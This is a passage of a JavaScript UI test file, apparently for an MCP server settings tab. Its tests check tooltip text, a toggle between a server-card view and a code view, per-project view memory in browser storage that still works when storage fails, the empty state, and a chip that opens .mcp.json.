  assert.ok(chip.querySelector('.info-hint-text').textContent.includes('MCP servers are stored in this file.'), 'the one tip is on the file');
  assert.equal(document.querySelector('.settings-info') ?? undefined, undefined, 'no (i) mark anywhere on the screen');
  assert.ok(!pageText().includes('Stored in .mcp.json'), 'the intro line is gone');
  assert.ok(document.querySelector('.mcp-add-field .info-hint-text').textContent.includes('It is never run.'), 'the add row explains itself in a tip');
  assert.ok(document.querySelector('.mcp-disclosure-tip .info-hint-text').textContent.includes('In your Codex settings'), 'so does Only in Codex');
  assert.equal(document.querySelector('.mcp-disclosure .mcp-count').textContent, '1');
  await click(toggle);
  assert.equal(codeToggle().getAttribute('aria-pressed'), 'true');
  assert.equal(codeToggle().getAttribute('data-tooltip'), 'Show servers');
  assert.ok(codeToggle().classList.contains('on'));
  assert.ok(document.querySelector('[data-code-editor]'), 'the whole body is the code');
  assert.equal(cards().length, 0, 'and not the cards');
  await click(codeToggle());
  assert.equal(cards().length, 2);
  await unmount();
});

test('no servers is one quiet line whose tip holds the longer explanation', async () => {
  reset({});
  await mount();
  const empty = document.querySelector('[data-mcp-empty]');
  assert.ok(empty.textContent.includes('No MCP servers yet'));
  assert.equal(document.querySelector('.secrets-empty') ?? undefined, undefined, 'no card slab');
  const tip = empty.closest('.tip-anchor').querySelector('.info-hint-text').textContent;
  assert.ok(tip.includes('extra abilities') && tip.includes('Add one below'), tip);
  await unmount();
});

test('the view is remembered per project in browser storage, and failing storage changes nothing', async () => {
  reset({ mcp: FILE, env: '' });
  await mount();
  await click(codeToggle());
  assert.equal(window.localStorage.getItem('stacki.settings.mcp.view:/project'), 'code');
  await unmount();
  await mount();
  assert.equal(codeToggle().getAttribute('aria-pressed'), 'true', 'opens where it was left');
  assert.ok(document.querySelector('[data-code-editor]'));
  await click(codeToggle());
  assert.equal(window.localStorage.getItem('stacki.settings.mcp.view:/project') ?? undefined, undefined, 'the default is stored as nothing');
  await unmount();
  window.localStorage.setItem('stacki.settings.mcp.view:/project', 'something-else');
  await mount();
  assert.equal(codeToggle().getAttribute('aria-pressed'), 'false', 'an unknown stored word reads as the servers view');
  await unmount();
  const original = Object.getOwnPropertyDescriptor(dom.window, 'localStorage');
  Object.defineProperty(dom.window, 'localStorage', {
    configurable: true,
    get() {
      throw new Error('storage is blocked');
    },
  });
  try {
    await mount();
    assert.equal(codeToggle().getAttribute('aria-pressed'), 'false');
    await click(codeToggle());
    assert.equal(codeToggle().getAttribute('aria-pressed'), 'true', 'the switch still works');
    await unmount();
  } finally {
    Object.defineProperty(dom.window, 'localStorage', original);
  }
});

test('the file chip opens .mcp.json where the host can, and is plain text where it cannot', async () => {
  reset({ mcp: FILE, env: '' });
  const opened = [];
  root = createRoot(document.getElementById('root'));
  await act(async () => root.render(React.createElement(panel.McpTab, { projectPath: '/project', openFile: (file) => opened.push(file) })));
  await settleAll();
  await click(document.querySelector('[data-file-chip-open]'));
  assert.deepEqual(opened, ['.mcp.json']);
  assert.equal(document.querySelector('[data-file-chip-open]').getAttribute('aria-label'), 'Open .mcp.json');
  await unmount();
  await mount();
  assert.equal(document.querySelector('[data-file-chip-open]') ?? undefined, undefined, 'no code window, no button');
  assert.equal(document.querySelector('.file-chip-name').tagName, 'SPAN');
  await unmount();
});
